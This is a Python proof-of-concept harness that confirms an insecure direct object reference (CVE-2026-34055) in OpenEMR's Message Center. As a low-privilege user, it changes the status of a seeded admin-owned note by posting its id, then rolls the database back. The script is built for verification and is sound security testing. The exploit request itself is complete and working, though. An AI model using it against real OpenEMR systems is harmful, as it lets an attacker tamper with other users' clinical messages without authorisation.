#!/usr/bin/env python3
"""
CVE-2026-34055 - OpenEMR < 8.0.0 Message Center pnotes IDOR (integrity) - CONFIRM with
DB snapshot/restore (read-safe: operates only on a seeded throwaway note, then rolls back).

interface/main/messages/messages.php task=save calls updatePnoteMessageStatus($noteid, ...)
with $noteid from POST and NO ownership check (unlike task=edit which calls
checkPnotesNoteId). updatePnoteMessageStatus() UPDATEs pnotes by id alone. A low-priv user
can change the message_status/activity of ANY note (another user's) by supplying its id.

This harness: seed an admin-owned throwaway note -> snapshot pnotes -> as low-priv flip its
status to 'Done' via task=save -> verify the change -> restore pnotes -> verify rollback.
Run via: AMENDER_PASSWORD=pass python3 data/pocs/synth_cve_2026_34055.py --target http://127.0.0.1:8081
"""
import argparse, os, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import db_snapshot as dbs
from _amender_lib import session_login, get_csrf


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://127.0.0.1:8081")
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    a, _ = ap.parse_known_args()
    port = int(a.target.rsplit(":", 1)[1].split("/")[0])
    c = dbs.DB_CONTAINER[port]

    dbs._sh(c, "mysql -uroot -proot openemr -e \"DELETE FROM pnotes WHERE title='AMNDR34055'; "
               "INSERT INTO pnotes (date,body,pid,user,groupname,title,activity,authorized,deleted,message_status,assigned_to) "
               "VALUES (NOW(),'victim',0,'admin','Default','AMNDR34055',1,1,0,'New','admin')\"")
    nid = dbs._sh(c, "mysql -uroot -proot openemr -N -e \"SELECT id FROM pnotes WHERE title='AMNDR34055'\"").stdout.strip()
    s0 = dbs._sh(c, f"mysql -uroot -proot openemr -N -e \"SELECT message_status FROM pnotes WHERE id={nid}\"").stdout.strip()
    dbs.snapshot(port, ["pnotes"])
    sess = session_login(a.target, a.site, a.user, a.password)
    if sess is None:
        print("[-] login failed"); return 2
    tok = get_csrf(sess, a.target, a.site)
    sess.post(a.target + "/interface/main/messages/messages.php", params={"site": a.site},
              data={"csrf_token_form": tok, "task": "save", "noteid": nid,
                    "form_message_status": "Done", "reply_to": ""}, timeout=20, verify=False)
    s1 = dbs._sh(c, f"mysql -uroot -proot openemr -N -e \"SELECT message_status FROM pnotes WHERE id={nid}\"").stdout.strip()
    dbs.restore(port, ["pnotes"])
    s2 = dbs._sh(c, f"mysql -uroot -proot openemr -N -e \"SELECT message_status FROM pnotes WHERE id={nid}\"").stdout.strip()
    dbs._sh(c, "mysql -uroot -proot openemr -e \"DELETE FROM pnotes WHERE title='AMNDR34055'\"")
    print(f"[proof] note {nid} (admin-owned) status before={s0} after_lowpriv={s1} after_restore={s2}")
    if s0 == "New" and s1 == "Done" and s2 == "New":
        print("[+] CVE-2026-34055 CONFIRMED - low-priv modified another user's note (IDOR), rolled back")
        return 0
    print("[-] not confirmed"); return 2


if __name__ == "__main__":
    sys.exit(main())
